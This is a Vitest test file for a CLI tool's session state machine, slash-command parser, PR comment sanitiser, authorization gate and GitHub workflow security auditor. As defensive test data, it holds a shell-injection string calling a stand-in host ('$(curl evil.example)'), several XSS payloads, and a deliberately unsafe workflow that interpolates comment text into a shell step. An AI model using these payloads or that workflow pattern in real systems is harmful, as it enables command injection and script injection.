import { describe, expect, it } from 'vitest';
import { CliExecutionSession } from '../../packages/cli/src/domain/cli-session.js';
import { ContrapunctumConfigFactory } from '../../packages/cli/src/domain/config.js';
import { SlashCommandCommentCard, SlashCommandInvocation } from '../../packages/cli/src/domain/slash-command.js';
import {
  AllowedAuthorAssociationSpec,
  IsPullRequestSpec,
  SlashCommandAuthorizationGate,
  SupportedSlashCommandSpec,
  WriteOrHigherPermissionSpec,
} from '../../packages/cli/src/domain/slash-gate.js';
import { WorkflowSecurityAuditor } from '../../packages/cli/src/domain/workflow-audit.js';

describe('T3 Pure Reducers & Security Specifications', () => {
  describe('CliExecutionSession', () => {
    it('transitions IDLE -> PARSED -> CONFIG_LOADED -> EXECUTING -> COMPLETED(0) for valid check', () => {
      const s0 = CliExecutionSession.idle();
      expect(s0.state).toBe('IDLE');

      const s1 = s0.parseArgv(['check', '--json', '--ref', 'HEAD']);
      expect(s1.state).toBe('PARSED');
      expect(s1.command?.kind).toBe('check');
      if (s1.command?.kind === 'check') {
        expect(s1.command.json).toBe(true);
      }

      const s2 = s1.attachConfig(null);
      expect(s2.state).toBe('CONFIG_LOADED');

      const s3 = s2.beginExecution();
      expect(s3.state).toBe('EXECUTING');

      const s4 = s3.completeWithOutput('{"ok":true}\n', true);
      expect(s4.state).toBe('COMPLETED');
      expect(s4.exitCode.toNumeric()).toBe(0);
    });

    it('transitions to FAILED_USAGE_OR_ENV(2) on unknown flags or invalid config', () => {
      const badFlag = CliExecutionSession.idle().parseArgv(['check', '--invalid-flag']);
      expect(badFlag.state).toBe('FAILED_USAGE_OR_ENV');
      expect(badFlag.exitCode.toNumeric()).toBe(2);

      const parsed = CliExecutionSession.idle().parseArgv(['check']);
      const badCfg = parsed.attachConfig('{bad-json');
      expect(badCfg.state).toBe('FAILED_USAGE_OR_ENV');
      expect(badCfg.exitCode.toNumeric()).toBe(2);
    });

    it('transitions to FAILED_DOMAIN_GATE(1) on drift failure', () => {
      const s = CliExecutionSession.idle()
        .parseArgv(['check', '--json'])
        .attachConfig(JSON.stringify({ coveredGlobs: ['src/**/*.ts'] }))
        .beginExecution()
        .failDomain('{"ok":false}\n', '');

      expect(s.state).toBe('FAILED_DOMAIN_GATE');
      expect(s.exitCode.toNumeric()).toBe(1);
    });

    it('enforces view lifecycle SERVING_LOCAL -> SHUTTING_DOWN -> COMPLETED(0)', () => {
      const s = CliExecutionSession.idle()
        .parseArgv(['view', 'main..HEAD', '--port', '0', '--no-open'])
        .attachConfig(JSON.stringify(ContrapunctumConfigFactory.defaults()))
        .beginExecution()
        .enterLocalServerMode('http://127.0.0.1:41234');

      expect(s.state).toBe('SERVING_LOCAL');

      const shuttingDown = s.requestShutdown('SIGINT');
      expect(shuttingDown.state).toBe('SHUTTING_DOWN');

      const done = shuttingDown.completeShutdown();
      expect(done.state).toBe('COMPLETED');
      expect(done.exitCode.toNumeric()).toBe(0);
    });

    it('rejects illegal state jumps', () => {
      const idle = CliExecutionSession.idle();
      expect(() => idle.beginExecution()).toThrow();
      expect(() => idle.completeWithOutput('', true)).toThrow();
      expect(() => idle.requestShutdown('SIGTERM')).toThrow();
    });
  });

  describe('SlashCommandInvocation & SlashCommandCommentCard', () => {
    it('parses only leading /c4 diff and /c4 impact and ignores trailing injection', () => {
      const diffCmd = SlashCommandInvocation.parse('/c4 diff --theme dark');
      expect(diffCmd?.action).toBe('diff');
      expect(diffCmd?.theme).toBe('dark');

      const injectCmd = SlashCommandInvocation.parse('/c4 impact $(curl evil.example)');
      expect(injectCmd?.action).toBe('impact');
      expect(injectCmd?.rawCommand).toBe('/c4 impact');

      expect(SlashCommandInvocation.parse('/c4 unknown')).toBeNull();
      expect(SlashCommandInvocation.parse('hello /c4 diff')).toBeNull();
    });

    it('renders sanitized PR comment card and rejects XSS payloads', () => {
      const card = SlashCommandCommentCard.create({
        title: 'Contrapunctum C1–C3 PR Delta',
        studioUrl: 'https://studio.example/gh/acme/widget/pull/42',
        rows: [
          {
            status: 'added',
            fqn: 'c1.sys.c2.api.c3.worker',
            kind: 'component',
            source: 'src/worker/index.ts',
          },
        ],
        sanitizedSvg: '<svg viewBox="0 0 10 10"><rect width="10" height="10"/></svg>',
      });

      const md = card.renderMarkdown();
      expect(md).toContain('## Contrapunctum C1–C3 PR Delta');
      expect(md).toContain('c1.sys.c2.api.c3.worker');
      expect(md).toContain('https://studio.example/gh/acme/widget/pull/42');

      expect(() => SlashCommandCommentCard.assertNoUnsanitizedHtml('<svg><script>alert(1)</script></svg>')).toThrow();
      expect(() =>
        SlashCommandCommentCard.assertNoUnsanitizedHtml('<svg><foreignObject></foreignObject></svg>'),
      ).toThrow();
      expect(() => SlashCommandCommentCard.assertNoUnsanitizedHtml('<svg onload="alert(1)"></svg>')).toThrow();
      expect(() => SlashCommandCommentCard.assertNoUnsanitizedHtml('<a href="javascript:alert(1)">x</a>')).toThrow();
    });
  });

  describe('SlashCommandAuthorizationGate (FIX-AC11-EVENTS)', () => {
    it('enforces composable specifications and fail-closed transitions', () => {
      const prSpec = new IsPullRequestSpec();
      const assocSpec = new AllowedAuthorAssociationSpec();
      const permSpec = new WriteOrHigherPermissionSpec();
      const cmdSpec = new SupportedSlashCommandSpec();
      expect(prSpec.and(assocSpec).isSatisfiedBy({ isPullRequest: true, authorAssociation: 'OWNER' })).toBe(true);
      expect(prSpec.not().isSatisfiedBy({ isPullRequest: false })).toBe(true);
      expect(permSpec.isSatisfiedBy({ livePermission: 'write' })).toBe(true);
      expect(cmdSpec.isSatisfiedBy({ commentBody: '/c4 impact' })).toBe(true);

      // EVT-NON-PR
      const nonPr = SlashCommandAuthorizationGate.receive({
        isPullRequest: false,
        authorAssociation: 'OWNER',
        commentBody: '/c4 diff',
      }).evaluateWithoutPermissionCheck();
      expect(nonPr.state).toBe('IGNORED_NOOP');
      expect(nonPr.shouldPostComment()).toBe(false);

      // EVT-UNAUTH-ASSOC
      const unauthAssoc = SlashCommandAuthorizationGate.receive({
        isPullRequest: true,
        authorAssociation: 'NONE',
        commentBody: '/c4 diff',
      }).evaluateWithoutPermissionCheck();
      expect(unauthAssoc.state).toBe('REJECTED_UNAUTHORIZED');
      expect(unauthAssoc.shouldPostComment()).toBe(false);

      // EVT-READ-ONLY
      const readOnly = SlashCommandAuthorizationGate.receive({
        isPullRequest: true,
        authorAssociation: 'COLLABORATOR',
        commentBody: '/c4 impact',
      }).evaluateWithPermission('read');
      expect(readOnly.state).toBe('REJECTED_UNAUTHORIZED');
      expect(readOnly.shouldPostComment()).toBe(false);

      // EVT-AUTH-INJECT
      const authorized = SlashCommandAuthorizationGate.receive({
        isPullRequest: true,
        authorAssociation: 'COLLABORATOR',
        commentBody: '/c4 impact $(curl evil.example)',
      }).evaluateWithPermission('write');
      expect(authorized.state).toBe('AUTHORIZED');
      expect(authorized.shouldPostComment()).toBe(true);
      expect(authorized.invocation?.action).toBe('impact');
    });
  });

  describe('WorkflowSecurityAuditor (M11.1, M11.2)', () => {
    it('passes hardened workflows and catches mutable tags and shell interpolation', () => {
      const safePullRequestYml = `
name: Drift Check
on:
  pull_request:
permissions: {}
jobs:
  drift:
    runs-on: ubuntu-latest
    permissions:
      contents: read
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683
        with:
          persist-credentials: false
      - run: pnpm exec contrapunctum check --json
`;
      expect(WorkflowSecurityAuditor.auditYaml('drift.yml', safePullRequestYml)).toEqual([]);

      const mutableTagYml = safePullRequestYml.replace(
        'actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683',
        'actions/checkout@v4',
      );
      expect(WorkflowSecurityAuditor.auditYaml('bad-tag.yml', mutableTagYml).some((v) => v.rule === 'M11.1')).toBe(
        true,
      );

      const shellInjectYml = `
name: Slash
on:
  issue_comment:
    types: [created]
permissions: {}
jobs:
  slash:
    runs-on: ubuntu-latest
    permissions:
      contents: read
      pull-requests: write
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683
        with:
          persist-credentials: false
      - run: echo "\${{ github.event.comment.body }}"
`;
      expect(WorkflowSecurityAuditor.auditYaml('bad-shell.yml', shellInjectYml).some((v) => v.rule === 'M11.2')).toBe(
        true,
      );
    });
  });
});
